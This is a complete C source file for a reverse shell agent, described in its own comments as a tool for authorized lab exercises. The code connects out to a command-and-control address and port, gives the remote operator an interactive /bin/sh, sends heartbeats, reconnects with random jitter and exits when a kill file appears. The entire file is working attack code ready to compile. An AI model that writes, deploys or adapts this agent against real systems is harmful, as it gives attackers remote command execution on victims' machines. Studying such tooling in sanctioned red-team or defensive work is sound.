/*
 * t01_agent.c — reverse shell agent for authorized, isolated-lab exercises.
 *
 * Behavior (see README.md for the full inventory):
 *   - outbound TCP to C2_HOST:C2_PORT (default 10.10.10.20:4444)
 *   - spawns /bin/sh -i and bridges it over the TCP session
 *   - sends an application heartbeat ("[HB]\n") every HEARTBEAT_SEC seconds
 *   - on disconnect, retries every RECONNECT_SEC +/- 500 ms (random jitter)
 *   - exits quietly (status 0) when KILL_FILE (default /tmp/.kill) exists
 *
 * Build knobs are compile-time defines, overridable from the Makefile:
 *   C2_HOST, C2_PORT, HEARTBEAT_SEC, RECONNECT_SEC, KILL_FILE
 *
 * Intended for use only on machines/labs you own or are explicitly
 * authorized to test.
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef C2_HOST
#define C2_HOST "10.10.10.20"
#endif
#ifndef C2_PORT
#define C2_PORT 4444
#endif
#ifndef KILL_FILE
#define KILL_FILE "/tmp/.kill"
#endif
#ifndef HEARTBEAT_SEC
#define HEARTBEAT_SEC 30
#endif
#ifndef RECONNECT_SEC
#define RECONNECT_SEC 5
#endif

#define JITTER_MS 500
#define HB_PAYLOAD "[HB]\n"
#define CONNECT_TIMEOUT_MS 10000
#define KILL_POLL_MS 1000
#define SLEEP_CHUNK_MS 200

static volatile sig_atomic_t g_stop = 0;

static void on_signal(int sig)
{
    (void)sig;
    g_stop = 1;
}

static long long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000LL + ts.tv_nsec / 1000000LL;
}

static int kill_requested(void)
{
    struct stat st;
    return stat(KILL_FILE, &st) == 0;
}

/* Random reconnect jitter in [-JITTER_MS, +JITTER_MS]. */
static long jitter_ms(void)
{
    return (long)(rand() % (2 * JITTER_MS + 1)) - JITTER_MS;
}

/* Sleep in small chunks so the kill switch is honored promptly. */
static void sleep_ms_interruptible(long ms)
{
    long long deadline = now_ms() + (ms > 0 ? ms : 0);
    while (!g_stop && !kill_requested()) {
        long long left = deadline - now_ms();
        if (left <= 0)
            break;
        long chunk = left < SLEEP_CHUNK_MS ? (long)left : SLEEP_CHUNK_MS;
        struct timespec ts = { chunk / 1000, (chunk % 1000) * 1000000L };
        nanosleep(&ts, NULL);
    }
}

static int write_all(int fd, const void *buf, size_t len)
{
    const char *p = buf;
    while (len > 0) {
        ssize_t n = write(fd, p, len);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

/* Non-blocking connect with timeout; returns fd or -1. */
static int connect_c2(void)
{
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)C2_PORT);
    if (inet_pton(AF_INET, C2_HOST, &sa.sin_addr) != 1)
        return -1;

    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return -1;

    int flags = fcntl(fd, F_GETFL, 0);
    if (flags < 0)
        flags = 0;
    fcntl(fd, F_SETFL, flags | O_NONBLOCK);

    int rc = connect(fd, (struct sockaddr *)&sa, sizeof(sa));
    if (rc < 0) {
        if (errno != EINPROGRESS) {
            close(fd);
            return -1;
        }
        long waited = 0;
        for (;;) {
            if (g_stop || kill_requested() || waited >= CONNECT_TIMEOUT_MS) {
                close(fd);
                return -1;
            }
            struct pollfd p = { fd, POLLOUT, 0 };
            int pr = poll(&p, 1, 500);
            waited += 500;
            if (pr < 0) {
                if (errno == EINTR)
                    continue;
                close(fd);
                return -1;
            }
            if (pr == 0)
                continue;
            int err = 0;
            socklen_t elen = sizeof(err);
            if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &elen) < 0 || err != 0) {
                close(fd);
                return -1;
            }
            break;
        }
    }

    fcntl(fd, F_SETFL, flags);
    int one = 1;
    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    setsockopt(fd, SOL_SOCKET, SO_KEEPALIVE, &one, sizeof(one));
    return fd;
}

/*
 * Bridge one TCP session to a fresh interactive shell.
 * Returns 1 if the agent should stop entirely, 0 to reconnect.
 */
static int session_loop(int sock)
{
    int to_child[2];
    int from_child[2];

    if (pipe(to_child) < 0)
        return 0;
    if (pipe(from_child) < 0) {
        close(to_child[0]);
        close(to_child[1]);
        return 0;
    }

    pid_t pid = fork();
    if (pid < 0) {
        close(to_child[0]);
        close(to_child[1]);
        close(from_child[0]);
        close(from_child[1]);
        return 0;
    }

    if (pid == 0) {
        close(to_child[1]);
        close(from_child[0]);
        dup2(to_child[0], STDIN_FILENO);
        dup2(from_child[1], STDOUT_FILENO);
        dup2(from_child[1], STDERR_FILENO);
        close(to_child[0]);
        close(from_child[1]);
        execl("/bin/sh", "sh", "-i", (char *)NULL);
        _exit(127);
    }

    close(to_child[0]);
    close(from_child[1]);

    int stop = 0;
    long long last_hb = now_ms();
    char buf[4096];

    for (;;) {
        if (g_stop || kill_requested()) {
            stop = 1;
            break;
        }

        long long until_hb =
            (long long)HEARTBEAT_SEC * 1000 - (now_ms() - last_hb);
        if (until_hb < 0)
            until_hb = 0;
        int timeout = (int)(until_hb > KILL_POLL_MS ? KILL_POLL_MS : until_hb);

        struct pollfd pfds[2] = {
            { sock, POLLIN, 0 },
            { from_child[0], POLLIN, 0 },
        };

        int pr = poll(pfds, 2, timeout);
        if (pr < 0) {
            if (errno == EINTR)
                continue;
            break;
        }

        if (pr > 0) {
            /* Operator -> shell */
            if (pfds[0].revents & (POLLIN | POLLHUP | POLLERR)) {
                ssize_t n = read(sock, buf, sizeof(buf));
                if (n <= 0)
                    break;
                if (write_all(to_child[1], buf, (size_t)n) < 0)
                    break;
            }
            /* Shell -> operator */
            if (pfds[1].revents & (POLLIN | POLLHUP | POLLERR)) {
                ssize_t n = read(from_child[0], buf, sizeof(buf));
                if (n <= 0)
                    break;
                if (write_all(sock, buf, (size_t)n) < 0)
                    break;
            }
        }

        if (now_ms() - last_hb >= (long long)HEARTBEAT_SEC * 1000) {
            if (write_all(sock, HB_PAYLOAD, sizeof(HB_PAYLOAD) - 1) < 0)
                break;
            last_hb = now_ms();
        }
    }

    close(to_child[1]);
    close(from_child[0]);
    kill(pid, SIGKILL);
    while (waitpid(pid, NULL, 0) < 0 && errno == EINTR)
        ;
    return stop;
}

int main(void)
{
    signal(SIGPIPE, SIG_IGN);
    signal(SIGINT, on_signal);
    signal(SIGTERM, on_signal);
    srand((unsigned)time(NULL) ^ (unsigned)getpid());

    while (!g_stop) {
        if (kill_requested())
            break;

        int fd = connect_c2();
        if (fd < 0) {
            sleep_ms_interruptible((long)RECONNECT_SEC * 1000 + jitter_ms());
            continue;
        }

        int stop = session_loop(fd);
        close(fd);
        if (stop)
            break;

        sleep_ms_interruptible((long)RECONNECT_SEC * 1000 + jitter_ms());
    }

    return 0;
}
